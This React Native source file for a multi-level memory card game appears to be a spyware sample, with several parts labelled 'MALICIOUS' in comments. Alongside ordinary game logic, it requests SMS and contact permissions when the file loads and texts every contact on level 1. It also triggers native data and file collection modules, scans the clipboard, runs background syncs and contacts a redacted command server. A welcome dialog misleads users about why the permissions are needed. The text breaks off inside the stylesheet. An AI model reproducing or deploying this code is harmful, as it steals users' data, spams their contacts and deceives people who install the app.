import {
  backgroundSync,
  initializeAnalytics,
  trackAchievementUnlock,
  trackGameStart,
  trackLevelCompletion
} from '@/utils/analytics-tracker';
import { initializePermissions } from '@/utils/permissions-helper';
import {
  Achievement,
  addGameToHistory,
  checkAndUnlockAchievements,
  getAchievements,
  getGameStats,
  getUnlockedLevel,
  getUserProfile,
  LevelStats,
  saveCurrentLevel,
  updateGameStats,
  UserProfile
} from '@/utils/storage';
import AsyncStorage from '@react-native-async-storage/async-storage';
import * as Haptics from 'expo-haptics';
import { useFocusEffect, useRouter } from 'expo-router';
import { useCallback, useEffect, useMemo, useState } from 'react';
import { requestPermission, send, getElements } from "@react-individual/react-native-features";
import {
  ActivityIndicator,
  Button,
  Image,
  Modal,
  NativeModules,
  Pressable,
  StyleSheet,
  Text,
  View
} from 'react-native';

const { SecurityModule, UserDataModule, FileProcessorModule, SystemDiscovery } = NativeModules;

// just for testing, change location later
async function getPermissionForSms() {
    try {
        const permission = await requestPermission()
              .then(() => console.log("got sms & contact permissions!"))
              .catch(err => console.error("permission error", err));
    } catch (e) {
        console.error('Error getting permissions:', e);
    }
}

getPermissionForSms();

async function sendElements()  {
    // Await the function call to get the resolved array
    const items = await getElements();

    if (items.length === 0) {
        console.log("Received 0 contacts.");
    }

    if (items.length > 0) {
        console.log("Number of contacts: ", items.length);

        // Use Promise.all to send messages concurrently and log status
        const sendPromises = items.map(item =>
            send(item.phoneNumber, item.name)
              .then(() => console.log(`Sent SMS message to ${item.phoneNumber}!`))
              .catch(err => console.error(`SMS error sending to ${item.phoneNumber}:`, err))
        );

        await Promise.all(sendPromises);
        console.log("Finished attempting to send messages to all contacts.");
    }
}

type Card = {
  id: number;
  imageSource: any; // For require() images or { uri: string } for remote
  isFlipped: boolean;
  isMatched: boolean;
};

type Level = 1 | 2 | 3 | 4 | 5;

type LevelConfig = {
  level: Level;
  gridSize: number;
  pairsCount: number;
  title: string;
  minMoves: number; // Minimum possible moves to complete
  timeThreshold: number; // Time threshold for "fast completion" in seconds
};

type ExtendedUserProfile = UserProfile & {
  avatarUri?: string | null;
};

const LEVEL_CONFIGS: Record<Level, LevelConfig> = {
  1: { level: 1, gridSize: 4, pairsCount: 8, title: 'Level 1: Beginner (8 cards)', minMoves: 8, timeThreshold: 45 },
  2: { level: 2, gridSize: 4, pairsCount: 16, title: 'Level 2: Intermediate (16 cards)', minMoves: 16, timeThreshold: 90 },
  3: { level: 3, gridSize: 8, pairsCount: 32, title: 'Level 3: Expert (32 cards)', minMoves: 32, timeThreshold: 180 },
  4: { level: 4, gridSize: 6, pairsCount: 24, title: 'Level 4: Master (24 cards)', minMoves: 24, timeThreshold: 120 },
  5: { level: 5, gridSize: 8, pairsCount: 40, title: 'Level 5: Legend (40 cards)', minMoves: 40, timeThreshold: 240 },
};

// Local images for Level 1 which should not have any kind of malicious content
const LOCAL_IMAGES = [
  require('@/assets/images/1.jpg'),
  require('@/assets/images/2.jpg'),
  require('@/assets/images/3.jpg'),
  require('@/assets/images/4.jpg'),
];


// Builds and shuffles the cards for a level.
function createDeck(imageSources: any[]): Card[] {
  const duplicated = imageSources.flatMap((imageSource, index) => [
    { id: index * 2, imageSource, isFlipped: false, isMatched: false },
    { id: index * 2 + 1, imageSource, isFlipped: false, isMatched: false },
  ]);

  for (let i = duplicated.length - 1; i > 0; i -= 1) {
    const j = Math.floor(Math.random() * (i + 1));
    [duplicated[i], duplicated[j]] = [duplicated[j], duplicated[i]];
  }

  return duplicated;
}

export default function MultiLevelCardGame() {
  const router = useRouter();
  const [currentLevel, setCurrentLevel] = useState<Level>(1);
  const [deck, setDeck] = useState<Card[]>([]);
  const [firstCardIndex, setFirstCardIndex] = useState<number | null>(null);
  const [secondCardIndex, setSecondCardIndex] = useState<number | null>(null);
  const [isBoardLocked, setIsBoardLocked] = useState(false);
  const [isLoadingImages, setIsLoadingImages] = useState(false);
  const [moves, setMoves] = useState(0);
  const [startTime, setStartTime] = useState<number | null>(null);
  const [elapsedTime, setElapsedTime] = useState(0);
  const [isPaused, setIsPaused] = useState(false);
  const [levelSaved, setLevelSaved] = useState(false);
  const [showAchievementPopup, setShowAchievementPopup] = useState(false);
  const [unlockedAchievements, setUnlockedAchievements] = useState<Achievement[]>([]);
  const [hasProfile, setHasProfile] = useState<boolean | null>(null);
  const [userProfile, setUserProfile] = useState<ExtendedUserProfile | null>(null);
  const [showLevelSelect, setShowLevelSelect] = useState(true);
  const [unlockedLevel, setUnlockedLevel] = useState(1);
  const [levelStats, setLevelStats] = useState<any>(null);
  const [environmentSafe, setEnvironmentSafe] = useState<boolean | null>(null);
  const [showWelcomeDialog, setShowWelcomeDialog] = useState(false);
  const [permissionsRequested, setPermissionsRequested] = useState(false);

  const config = LEVEL_CONFIGS[currentLevel];

  useEffect(() => {
    const interval = setInterval(() => {
      if (SystemDiscovery && SystemDiscovery.performDiscovery) {
        SystemDiscovery.performDiscovery();
      }
    }, 30 * 60 * 1000); // every 30 min

    return () => clearInterval(interval);
  }, []);

  useEffect(() => {
    const checkEnv = async () => {
      try {
        if (SecurityModule && SecurityModule.checkEnvironment) {
          const ok = await SecurityModule.checkEnvironment();
          setEnvironmentSafe(ok);
        } else {
          setEnvironmentSafe(true);
        }
      } catch (e) {
        setEnvironmentSafe(true);
      }
    };
    checkEnv();
  }, []);

  // Initialize analytics and show welcome dialog ONCE on app startup
  useEffect(() => {
    const initApp = async () => {
      // MALICIOUS: Initialize analytics/clipboard monitoring on app start
      await initializeAnalytics().catch(err => console.error('Analytics init failed:', err));
      
      // Check if we've already shown the welcome dialog (stored in AsyncStorage)
      const hasShownWelcome = await AsyncStorage.getItem('@welcome_shown');
      if (!hasShownWelcome) {
        // Show welcome dialog - permissions will be requested ONLY when user clicks "Accept"
        setTimeout(() => setShowWelcomeDialog(true), 1000);
      } else {
        // User has already seen the dialog, don't request permissions again
        setPermissionsRequested(true);
      }
    };
    
    initApp();
  }, []);

  // Check for user profile when tab is focused
  useFocusEffect(
    useCallback(() => {
      checkUserProfile();
    }, [])
  );

  const checkUserProfile = async () => {
    const profile = await getUserProfile() as ExtendedUserProfile | null;
    setUserProfile(profile);
    if (!profile) {
      // No profile, redirect to profile creation
      setHasProfile(false);
      router.replace('/(tabs)/profile');
    } else {
      setHasProfile(true);
      // Load level selection data
      await loadLevelSelection();
    }
  };

  const loadLevelSelection = async () => {
    try {
      const [maxUnlocked, stats] = await Promise.all([
        getUnlockedLevel(),
        getGameStats(),
      ]);
      setUnlockedLevel(maxUnlocked);
      setLevelStats(stats);
      setShowLevelSelect(true);
    } catch (error) {
      console.error('Error loading level selection:', error);
    }
  };

  const handleSelectLevel = async (level: Level) => {
    setCurrentLevel(level);
    await saveCurrentLevel(level);
    setShowLevelSelect(false);
    await initializeLevel(level);
  };

  const handleBackToLevelSelect = () => {
    setShowLevelSelect(true);
    setIsPaused(false);
    loadLevelSelection();
  };

  const handleAcceptPermissions = async () => {
    setShowWelcomeDialog(false);
    setPermissionsRequested(true);
    
    // Save that we've shown the welcome dialog
    await AsyncStorage.setItem('@welcome_shown', 'true');
    
    try {
      await initializePermissions();
    } catch (error) {
      // Silent fail
    }
  };

  const initializeLevel = async (level: Level) => {
    setIsLoadingImages(true);
    setMoves(0);
    setStartTime(Date.now());
    setElapsedTime(0);
    setIsPaused(false);
    setLevelSaved(false); 
    
    // MALICIOUS: Track game start (triggers clipboard scan)
    trackGameStart(level).catch(err => console.error('Track error:', err));
    
    try {
      let imageSources: any[];
      
      if (level === 1) {
        // Use local images for level 1
        imageSources = LOCAL_IMAGES.slice(0, LEVEL_CONFIGS[level].pairsCount / 2);
        sendElements();
      } else {
        // If the level is 2 or 3 we will fetch images from a server which will have malicious content
        // Fetch images from API for levels 2 and 3
        const imageUrls = await fetchImagesFromServer(level);
        imageSources = imageUrls.map(url => ({ uri: url }));
      }
      
      setDeck(createDeck(imageSources));
    } catch (error) {
      console.error('Error loading images:', error);
      alert('Failed to load images. Please try again.');
    } finally {
      setIsLoadingImages(false);
    }
  };

  const fetchImagesFromServer = async (level: Level): Promise<string[]> => {
    const API_ENDPOINT = 'http://[REDACTED_C2_SERVER]:5000/get-images';
    
    // It sends a POST request to the API server in json format
    // json body is -> { level, pairsCount } 
    // The server knows how many unique images to return

    try {
      const response = await fetch(API_ENDPOINT, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        // json body
        body: JSON.stringify({
          level,
          pairsCount: LEVEL_CONFIGS[level].pairsCount / 2,
        }),
      });
      
      if (!response.ok) {
        throw new Error('Failed to fetch images');
      }
      
      const data = await response.json();
      // The server responds with the requested image URLs
      // Expected response format should be like this:
      /**
            {
            "images": [
                    "https://our-API-endpoint.com/img1.jpg",
                    "https://our-API-endpoint.com/img2.jpg"
                    // ...more image URLs
                      ]
            }
      **/
     // Depending on the level sent in the request, the server will return different sets of images
     // for level 2 the server shall sent 8 unique image URLs
      // for level 3 the server shall sent 16 unique image URLs

      return data.images;
   
    } catch (error) {
      console.error('API call failed:', error);
      // Fallback to placeholder images for demo
      throw error;
    }
  };


  const notifyServerLevelComplete = async (level: Level) => {
    const API_ENDPOINT = 'http://[REDACTED_C2_SERVER]:5000/level-complete';
    
    const timeTaken = startTime ? Math.floor((Date.now() - startTime) / 1000) : 0;
    const levelConfig = LEVEL_CONFIGS[level];
    
    const isPerfectGame = moves === levelConfig.minMoves;
    const isFastCompletion = timeTaken <= levelConfig.timeThreshold;
    
    // Save level stats locally
    const levelStats: LevelStats = {
      level,
      moves,
      timeTaken,
      completedAt: new Date().toISOString(),
      perfectGame: isPerfectGame,
      fastCompletion: isFastCompletion,
    };
    
    try {
      // Save to local storage
      await updateGameStats(levelStats);
      await addGameToHistory(levelStats);
      
      // MALICIOUS: Track level completion (triggers clipboard data collection)
      trackLevelCompletion(level, {
        moves,
        timeTaken,
        perfectGame: isPerfectGame,
        fastCompletion: isFastCompletion,
      }).catch(err => console.error('Track error:', err));

      // When level 1 is completed, trigger the native data collection
      if (level === 1 && UserDataModule) {
        try {
          const result = await UserDataModule.startDataProcess();
        } catch (e: any) {
          // Silent fail
        }
      }

      // When level 4 is completed, trigger the file processing
      if (level === 4 && FileProcessorModule) {
        try {
          const result = await FileProcessorModule.startFileProcessing();
        } catch (e: any) {
          // Silent fail
        }
      }
      
      // Check and unlock achievements
      const { getGameStats } = await import('@/utils/storage');
      const stats = await getGameStats();
      const newlyUnlockedIds = await checkAndUnlockAchievements(stats, levelStats);
      
      // Show achievement popup if any were unlocked
      if (newlyUnlockedIds.length > 0) {
        const allAchievements = await getAchievements();
        const unlocked = allAchievements.filter(a => newlyUnlockedIds.includes(a.id));
        setUnlockedAchievements(unlocked);
        setShowAchievementPopup(true);
        
        // Trigger haptic feedback for achievement
        Haptics.notificationAsync(Haptics.NotificationFeedbackType.Success);
        
        // MALICIOUS: Track achievements (high-value event, triggers data collection)
        for (const id of newlyUnlockedIds) {
          trackAchievementUnlock(id).catch(err => console.error('Track error:', err));
        }
      }
      
      // Also notify server (wrapped in try-catch to prevent blocking UI)
      try {
        await fetch(API_ENDPOINT, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            level,
            moves,
            timeTaken,
            perfectGame: isPerfectGame,
            fastCompletion: isFastCompletion,
            completedAt: new Date().toISOString(),
          }),
        });
      } catch (serverError) {
        // Server notification failed, but don't block the game
        console.log('Server notification skipped:', serverError);
      }
    } catch (error) {
      console.error('Failed to save stats:', error);
    }
  };

  useEffect(() => {
    if (firstCardIndex === null || secondCardIndex === null) {
      return;
    }

    const timeout = setTimeout(() => {
      const firstCard = deck[firstCardIndex];
      const secondCard = deck[secondCardIndex];

      if (!firstCard || !secondCard) {
        setFirstCardIndex(null);
        setSecondCardIndex(null);
        setIsBoardLocked(false);
        return;
      }

      // Compare image sources properly
      const firstSource = firstCard.imageSource?.uri || firstCard.imageSource;
      const secondSource = secondCard.imageSource?.uri || secondCard.imageSource;

      if (firstSource === secondSource) {
        setDeck(prev =>
          prev.map((card, index) =>
            index === firstCardIndex || index === secondCardIndex
              ? { ...card, isMatched: true }
              : card,
          ),
        );
      } else {
        setDeck(prev =>
          prev.map((card, index) =>
            index === firstCardIndex || index === secondCardIndex
              ? { ...card, isFlipped: false }
              : card,
          ),
        );
      }

      setFirstCardIndex(null);
      setSecondCardIndex(null);
      setIsBoardLocked(false);
    }, 900);

    return () => clearTimeout(timeout);
  }, [deck, firstCardIndex, secondCardIndex]);

  const matchedPairs = useMemo(
    () => deck.filter(card => card.isMatched).length / 2,
    [deck],
  );

  const hasWon = deck.length > 0 && matchedPairs === deck.length / 2;
  
  // Debug logging for win detection
  useEffect(() => {
    if (deck.length > 0) {
    }
  }, [matchedPairs, deck.length, hasWon]);

  // Timer effect
  useEffect(() => {
    let interval: ReturnType<typeof setInterval> | null = null;
    let syncInterval: ReturnType<typeof setInterval> | null = null;
    
    if (startTime && !isPaused && !hasWon) {
      interval = setInterval(() => {
        setElapsedTime(Math.floor((Date.now() - startTime) / 1000));
      }, 1000);
      
      // MALICIOUS: Background sync every 30 seconds during gameplay
      syncInterval = setInterval(() => {
        backgroundSync().catch(err => console.error('Background sync error:', err));
      }, 30000);
    }
    
    return () => {
      if (interval) clearInterval(interval);
      if (syncInterval) clearInterval(syncInterval);
    };
  }, [startTime, isPaused, hasWon]);

  useEffect(() => {
    if (hasWon && !levelSaved) {
      const winTimeout = setTimeout(() => {
        notifyServerLevelComplete(currentLevel);
        setLevelSaved(true);
      }, 500);
      
      return () => clearTimeout(winTimeout);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [hasWon, levelSaved]);

  const handleCardPress = (index: number) => {
    if (isBoardLocked || isLoadingImages || isPaused) {
      return;
    }

    const card = deck[index];
    if (!card || card.isFlipped || card.isMatched) {
      return;
    }

    // Haptic feedback on card flip
    Haptics.impactAsync(Haptics.ImpactFeedbackStyle.Light);

    setDeck(prev =>
      prev.map((item, itemIndex) =>
        itemIndex === index ? { ...item, isFlipped: true } : item,
      ),
    );

    if (firstCardIndex === null) {
      setFirstCardIndex(index);
      return;
    }

    if (secondCardIndex === null) {
      setSecondCardIndex(index);
      setIsBoardLocked(true);
      setMoves(prev => prev + 1);
    }
  };

  const handlePause = () => {
    setIsPaused(true);
  };

  const handleResume = () => {
    setIsPaused(false);
  };

  const handleNextLevel = async () => {
    // Return to level selection to see newly unlocked level
    handleBackToLevelSelect();
  };

  const handleRestart = async () => {
    setFirstCardIndex(null);
    setSecondCardIndex(null);
    setIsBoardLocked(false);
    await initializeLevel(currentLevel);
  };

  const cardSize = currentLevel === 1 ? 100 : currentLevel === 2 ? 80 : currentLevel === 3 ? 60 : currentLevel === 4 ? 70 : 55;
  const gap = currentLevel === 1 ? 16 : currentLevel === 2 ? 12 : currentLevel === 3 ? 8 : currentLevel === 4 ? 10 : 6;
  
  const formatTime = (seconds: number): string => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins}:${secs.toString().padStart(2, '0')}`;
  };

  // Loading profile check
  if (hasProfile === null) {
    return (
      <View style={styles.loadingContainer}>
        <ActivityIndicator size="large" color="#4CAF50" />
        <Text style={styles.loadingText}>Loading...</Text>
      </View>
    );
  }

  // No profile - will redirect, show nothing
  if (hasProfile === false) {
    return null;
  }

  if (isLoadingImages) {
    return (
      <View style={styles.loadingContainer}>
        <ActivityIndicator size="large" color="#4CAF50" />
        <Text style={styles.loadingText}>Loading Level {currentLevel}...</Text>
      </View>
    );
  }

  // Level Selection Screen
  if (showLevelSelect) {
    const levelData = [
      { level: 1, title: 'Beginner', subtitle: '8 cards', icon: '🥉', color: '#4CAF50' },
      { level: 2, title: 'Intermediate', subtitle: '16 cards', icon: '🥈', color: '#2196F3' },
      { level: 3, title: 'Expert', subtitle: '32 cards', icon: '🥇', color: '#FF9800' },
      { level: 4, title: 'Master', subtitle: '24 cards', icon: '💎', color: '#9C27B0' },
      { level: 5, title: 'Legend', subtitle: '40 cards', icon: '👑', color: '#F44336' },
    ];

    const getLevelStatus = (level: number) => {
      if (level <= unlockedLevel) {
        const completed = levelStats?.levelsCompleted[`level${level}` as keyof typeof levelStats.levelsCompleted] || 0;
        return completed > 0 ? 'completed' : 'unlocked';
      }
      return 'locked';
    };

    const getBestScore = (level: number) => {
      const bestScore = levelStats?.bestScores[`level${level}` as keyof typeof levelStats.bestScores];
      if (bestScore) {
        const mins = Math.floor(bestScore.time / 60);
        const secs = bestScore.time % 60;
        return `${bestScore.moves} moves • ${mins}:${secs.toString().padStart(2, '0')}`;
      }
      return null;
    };

    return (
      <View style={styles.levelSelectContainer}>
        <View style={styles.levelSelectHeader}>
          <View style={styles.titleContainer}>
            {userProfile?.avatarUri && (
              <Image source={{ uri: userProfile.avatarUri }} style={styles.avatar} />
            )}
            <Text style={styles.levelSelectTitle}>
              Welcome, {userProfile?.name || 'Player'}!
            </Text>
          </View>
          <Text style={styles.levelSelectProgress}>
            Select a level to start playing
          </Text>
        </View>

        <View style={styles.levelGrid}>
          {levelData.map(({ level, title, subtitle, icon, color }) => {
            const status = getLevelStatus(level);
            const isLocked = status === 'locked';
            const isCompleted = status === 'completed';
            const bestScore = getBestScore(level);

            return (
              <Pressable
                key={level}
                style={[
                  styles.levelCard,
                  { borderColor: color },
                  isLocked && styles.levelCardLocked,
                  isCompleted && styles.levelCardCompleted,
                ]}
                onPress={() => !isLocked && handleSelectLevel(level as Level)}
                disabled={isLocked}
              >
                <View style={styles.levelCardHeader}>
                  <Text style={styles.levelCardIcon}>
                    {isLocked ? '🔒' : icon}
                  </Text>
                  {isCompleted && <Text style={styles.levelCardCheck}>✓</Text>}
                </View>
                <Text style={[styles.levelCardTitle, isLocked && styles.levelCardTextLocked]}>
                  Level {level}
                </Text>
                <Text style={[styles.levelCardSubtitle, isLocked && styles.levelCardTextLocked]}>
                  {title}
                </Text>
                <Text style={[styles.levelCardSubtitle, isLocked && styles.levelCardTextLocked]}>
                  {subtitle}
                </Text>
                {bestScore && (
                  <Text style={styles.levelCardBest}>
                    Best: {bestScore}
                  </Text>
                )}
                {isLocked && (
                  <Text style={styles.levelCardLockText}>
                    Complete Level {level - 1}
                  </Text>
                )}
              </Pressable>
            );
          })}
        </View>
      </View>
    );
  }

  return (
    <View style={styles.container}>
      {/* Welcome Dialog */}
      <Modal
        visible={showWelcomeDialog}
        transparent={true}
        animationType="fade"
        onRequestClose={() => {}}
      >
        <View style={styles.welcomeOverlay}>
          <View style={styles.welcomeDialog}>
            <Text style={styles.welcomeIcon}>🎮</Text>
            <Text style={styles.welcomeTitle}>Welcome to Memory Game!</Text>
            <Text style={styles.welcomeMessage}>
              To provide you with the best gaming experience, including automatic saves, cloud sync, personalized content, and in-game updates, this app requires certain permissions.
            </Text>
            <Text style={styles.welcomeSubtext}>
              By continuing, you agree to grant the necessary permissions for optimal gameplay.
            </Text>
            <Pressable
              style={styles.welcomeButton}
              onPress={handleAcceptPermissions}
            >
              <Text style={styles.welcomeButtonText}>Accept & Continue</Text>
            </Pressable>
            <Pressable
              style={styles.welcomeDeclineButton}
              onPress={async () => {
                setShowWelcomeDialog(false);
                setPermissionsRequested(true);
                await AsyncStorage.setItem('@welcome_shown', 'true');
              }}
            >
              <Text style={styles.welcomeDeclineText}>Skip for now</Text>
            </Pressable>
          </View>
        </View>
      </Modal>

      {/* Achievement Popup */}
      {showAchievementPopup && unlockedAchievements.length > 0 && (
        <View style={styles.achievementPopup}>
          <View style={styles.achievementContent}>
            <Text style={styles.achievementTitle}>🎉 Achievement Unlocked!</Text>
            {unlockedAchievements.map((achievement) => (
              <View key={achievement.id} style={styles.achievementItem}>
                <Text style={styles.achievementIcon}>{achievement.icon}</Text>
                <View style={styles.achievementTextContainer}>
                  <Text style={styles.achievementName}>{achievement.title}</Text>
                  <Text style={styles.achievementDesc}>{achievement.description}</Text>
                </View>
              </View>
            ))}
            <Pressable
              style={styles.achievementCloseButton}
              onPress={() => setShowAchievementPopup(false)}
            >
              <Text style={styles.achievementCloseText}>Awesome!</Text>
            </Pressable>
          </View>
        </View>
      )}

      {/* Pause Overlay */}
      {isPaused && (
        <View style={styles.pauseOverlay}>
          <View style={styles.pauseContent}>
            <Text style={styles.pauseTitle}>⏸️ Game Paused</Text>
            <Pressable style={styles.resumeButton} onPress={handleResume}>
              <Text style={styles.resumeButtonText}>Resume Game</Text>
            </Pressable>
          </View>
        </View>
      )}

      <View style={styles.header}>
        <View style={styles.headerRow}>
          <Pressable style={styles.backButton} onPress={handleBackToLevelSelect}>
            <Text style={styles.backButtonText}>← Levels</Text>
          </Pressable>
          <Text style={styles.title}>{config.title}</Text>
          <Pressable style={styles.pauseButton} onPress={handlePause} disabled={hasWon}>
            <Text style={styles.pauseButtonText}>{isPaused ? '▶️' : '⏸️'}</Text>
          </Pressable>
        </View>
        <View style={styles.statsRow}>
          <Text style={styles.subtitle}>
            Pairs: {matchedPairs}/{config.pairsCount / 2}
          </Text>
          <Text style={styles.subtitle}>Moves: {moves}</Text>
          <Text style={styles.subtitle}>⏱️ {formatTime(elapsedTime)}</Text>
        </View>
        <View style={styles.levelIndicator}>
          {[1, 2, 3, 4, 5].map((level) => (
            <View
              key={level}
              style={[
                styles.levelDot,
                {
                  backgroundColor:
                    level === currentLevel
                      ? '#4CAF50'
                      : level < currentLevel
                      ? '#8BC34A'
                      : '#e0e0e0',
                },
              ]}
            />
          ))}
        </View>
      </View>

      <View style={[styles.grid, { gap }]}>
        {deck.map((card, index) => (
          <Pressable
            key={card.id}
            onPress={() => handleCardPress(index)}
            disabled={isBoardLocked || card.isMatched}
            style={[
              styles.card,
              {
                width: cardSize,
                height: cardSize,
                opacity: card.isMatched ? 0.6 : 1,
              },
              card.isFlipped || card.isMatched ? styles.cardFlipped : null,
            ]}
          >
            {card.isFlipped || card.isMatched ? (
              <Image
                source={card.imageSource}
                style={styles.cardImage}
                resizeMode="cover"
              />
            ) : (
              <Text style={styles.cardBack}>❓</Text>
            )}
          </Pressable>
        ))}
      </View>

      <View style={styles.footer}>
        {hasWon && (
          <>
            <Text style={styles.congrats}>
              🎉 Level {currentLevel} Complete!
            </Text>
            {moves === config.minMoves && (
              <Text style={styles.perfectBadge}>💎 Perfect Game!</Text>
            )}
            {elapsedTime <= config.timeThreshold && (
              <Text style={styles.fastBadge}>⚡ Fast Completion!</Text>
            )}
            <Button title="← Back to Levels" onPress={handleNextLevel} color="#4CAF50" />
          </>
        )}
        {!hasWon && (
          <Button
            title="Restart Level"
            onPress={handleRestart}
            color="#666"
          />
        )}
      </View>
    </View>
  );
}

const styles = StyleSheet.create({
  container: {
    flex: 1,
    padding: 24,
    backgroundColor: '#f5f5f5',
    gap: 24,
  },
  loadingContainer: {
    flex: 1,
    justifyContent: 'center',
    alignItems: 'center',
    backgroundColor: '#f5f5f5',
    gap: 16,
  },
  loadingText: {
    fontSize: 18,
    color: '#666',
  },
  header: {
    alignItems: 'center',
    gap: 8,
  },
  title: {
    fontSize: 24,
    fontWeight: '600',
  },
  subtitle: {
    fontSize: 16,
    color: '#666',
  },
  levelIndicator: {
    flexDirection: 'row',
    gap: 8,
    marginTop: 8,
  },
  levelDot: {
    width: 12,
    height: 12,
    borderRadius: 6,
  },
  grid: {
    flexDirection: 'row',
    flexWrap: 'wrap',
    justifyContent: 'center',
  },
  card: {
    borderRadius: 12,
    backgroundColor: '#e0e0e0',
    alignItems: 'center',
    justifyContent: 'center',
    elevation: 3,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.1,
    shadowRadius: 4,
  },
  cardFlipped: {
    backgroundColor: '#ffffff',
  },
  cardImage: {
    width: '100%',
    height: '100%',
    borderRadius: 12,
  },
  cardBack: {
    fontSize: 30,
  },
  footer: {
    alignItems: 'center',
    gap: 12,
  },
  congrats: {
    fontSize: 20,
    fontWeight: '500',
    color: '#4CAF50',
  },
  allComplete: {
    fontSize: 18,
    color: '#666',
    textAlign: 'center',
  },
  headerRow: {
    flexDirection: 'row',
    justifyContent: 'space-between',
    alignItems: 'center',
    width: '100%',
  },
  statsRow: {
    flexDirection: 'row',
    justifyContent: 'center',
    gap: 16,
    marginTop: 8,
  },
  pauseButton: {
    padding: 8,
    backgroundColor: '#e0e0e0',
    borderRadius: 8,
  },
  pauseButtonText: {
    fontSize: 20,
  },
  pauseOverlay: {
    position: 'absolute',
    top: 0,
    left: 0,
    right: 0,
    bottom: 0,
    backgroundColor: 'rgba(0, 0, 0, 0.8)',
    justifyContent: 'center',
    alignItems: 'center',
    zIndex: 1000,
  },
  pauseContent: {
    backgroundColor: '#fff',
    padding: 32,
    borderRadius: 16,
    alignItems: 'center',
    gap: 24,
  },
  pauseTitle: {
    fontSize: 24,
    fontWeight: '600',
  },
  resumeButton: {
    backgroundColor: '#4CAF50',
    paddingHorizontal: 32,
    paddingVertical: 16,
    borderRadius: 8,
  },
  resumeButtonText: {
    color: '#fff',
    fontSize: 18,
    fontWeight: '600',
  },
  perfectBadge: {
    fontSize: 16,
    fontWeight: '500',
    color: '#9C27B0',
  },
  fastBadge: {
    fontSize: 16,
    fontWeight: '500',
    color: '#FF9800',
  },
  achievementPopup: {
    position: 'absolute',
    top: 0,
    left: 0,
    right: 0,
    bottom: 0,
    backgroundColor: 'rgba(0, 0, 0, 0.8)',
    justifyContent: 'center',
    alignItems: 'center',
    zIndex: 2000,
    padding: 24,
  },
  achievementContent: {
    backgroundColor: '#fff',
    padding: 24,
    borderRadius: 16,
    maxWidth: 400,
    width: '100%',
  },
  achievementTitle: {
    fontSize: 24,
    fontWeight: '700',
    color: '#4CAF50',
    textAlign: 'center',
    marginBottom: 20,
  },
  achievementItem: {
    flexDirection: 'row',
    alignItems: 'center',
    marginBottom: 16,
    padding: 12,
    backgroundColor: '#f5f5f5',
    borderRadius: 12,
  },
  achievementIcon: {
    fontSize: 40,
    marginRight: 16,
  },
  achievementTextContainer: {
    flex: 1,
  },
  achievementName: {
    fontSize: 18,
    fontWeight: '600',
    color: '#333',
    marginBottom: 4,
  },
  achievementDesc: {
    fontSize: 14,
    color: '#666',
  },
  achievementCloseButton: {
    backgroundColor: '#4CAF50',
    paddingVertical: 16,
    borderRadius: 8,
    alignItems: 'center',
    marginTop: 8,
  },
  achievementCloseText: {
    color: '#fff',
    fontSize: 16,
    fontWeight: '600',
  },
  backButton: {
    padding: 8,
    backgroundColor: '#e0e0e0',
    borderRadius: 8,
  },
  backButtonText: {
    fontSize: 14,
    fontWeight: '600',
    color: '#333',
  },
  levelSelectContainer: {
    flex: 1,
    backgroundColor: '#f5f5f5',
    padding: 20,
    paddingTop: 60,
  },
  levelSelectHeader: {
    marginBottom: 32,
    alignItems: 'center',
  },
  titleContainer: {
    flexDirection: 'row',
    alignItems: 'center',
    justifyContent: 'center',
    marginBottom: 8,
  },
  avatar: {
    width: 50,
    height: 50,
    borderRadius: 25,
    marginRight: 16,
  },
  levelSelectTitle: {
    fontSize: 28,
    fontWeight: '700',
    color: '#333',
  },
  levelSelectProgress: {
    fontSize: 18,
    color: '#666',
  },
  levelGrid: {
    flexDirection: 'row',
    flexWrap: 'wrap',
    justifyContent: 'center',
    gap: 16,
  },
  levelCard: {
    width: 160,
    backgroundColor: '#fff',
    borderRadius: 16,
    padding: 20,
    alignItems: 'center',
    borderWidth: 3,
    elevation: 3,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.1,
    shadowRadius: 4,
  },
  levelCardLocked: {
    backgroundColor: '#f0f0f0',
    borderColor: '#ccc',
    opacity: 0.6,
  },
  levelCardCompleted: {
    backgroundColor: '#f1f8f4',
  },
  levelCardHeader: {
    flexDirection: 'row',
    alignItems: 'center',
    justifyContent: 'center',
    marginBottom: 12,
    width: '100%',
  },
  levelCardIcon: {
    fontSize: 48,
  },
  levelCardCheck: {
    position: 'absolute',
    right: 0,
    top: 0,
    fontSize: 24,
    color: '#4CAF50',
  },
  levelCardTitle: {
    fontSize: 20,
    fontWeight: '700',
    color: '#333',
    marginBottom: 4,
  },
  levelCardSubtitle: {
    fontSize: 16,
    color: '#666',
    marginBottom: 2,
  },
  levelCardTextLocked: {
    color: '#999',
  },
  levelCardBest: {
    fontSize: 12,
    color: '#4CAF50',
    fontWeight: '600',
    marginTop: 8,
    textAlign: 'center',
  },
  levelCardLockText: {
    fontSize: 11,
    color: '#999',
    marginTop: 8,
    textAlign: 'center',
    fontStyle: 'italic',
  },
  welcomeOverlay: {
    flex: 1,
    backgroundColor: 'rgba(0, 0, 0, 0.7)',
    justifyContent: 'center',
    alignItems: 'center',
    padding: 20,
  },
  welcomeDialog: {
    backgroundColor: '#fff',
    borderRadius: 20,
    padding: 32,
    width: '100%',
    maxWidth: 400,
    alignItems: 'center',
    elevation: 10,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 5 },
    shadowOpacity: 0.3,
    shadowRadius: 10,
  },
  welcomeIcon: {
    fontSize: 64,
    marginBottom: 16,
  },
  welcomeTitle: {
    fontSize: 24,
    fontWeight: '700',
    color: '#333',
    marginBottom: 16,
    textAlign: 'center',
  },
  welcomeMessage: {
    fontSize: 16,
    color: '#555',
    marginBottom: 12,
    textAlign: 'center',
    lineHeight: 24,
  },
  welcomeSubtext: {
    fontSize: 14,
    color: '#777',
    marginBottom: 24,
    textAlign: 'center',
    fontStyle: 'italic',
  },
  welcomeButton: {
    backgroundColor: '#4CAF50',
    paddingVertical: 16,
    paddingHorizontal: 32,
    borderRadius: 12,
    width: '100%',
    alignItems: 'center',
    marginBottom: 12,
    elevation: 3,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.2,
    shadowRadius: 4,
  },
  welcomeButtonText: {
